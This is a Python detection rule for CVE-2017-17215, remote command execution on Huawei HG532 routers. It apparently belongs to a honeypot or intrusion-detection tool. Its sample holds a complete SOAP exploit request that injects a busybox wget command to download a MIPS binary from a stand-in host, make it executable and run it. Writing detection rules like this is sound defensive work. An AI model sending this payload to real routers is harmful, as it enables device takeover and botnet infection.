from detection.rules.rule import Rule, Route, Extract, Sample

SAMPLE_BODY = (
    '<?xml version="1.0" ?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" '
    's:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><s:Body>'
    '<u:Upgrade xmlns:u="urn:schemas-upnp-org:service:WANPPPConnection:1">'
    '<NewStatusURL>$(/bin/busybox wget -g 203.0.113.5 -l /tmp/kh -r /mips; /bin/busybox chmod 777 /tmp/kh; '
    '/tmp/kh huawei.rep)</NewStatusURL><NewDownloadURL>$(echo HUAWEIUPNP)</NewDownloadURL>'
    '</u:Upgrade></s:Body></s:Envelope>'
)


class Cve_2017_17215(Rule):

    cve = "CVE-2017-17215"
    description = "Huawei HG532 router remote command execution"
    tags = ('iot', 'rce')
    routes = (
        Route('POST', contains='/ctrlt/DeviceUpgrade_1',
              extract=Extract('body', r'<NewStatusURL>\$\((.*)\)</NewStatusURL>')),
    )
    keywords = ('HG532',)
    samples = (
        Sample('POST', '/ctrlt/DeviceUpgrade_1', port=37215, body=SAMPLE_BODY,
               command='/bin/busybox wget -g 203.0.113.5 -l /tmp/kh -r /mips; /bin/busybox chmod 777 /tmp/kh; '
                       '/tmp/kh huawei.rep'),
    )
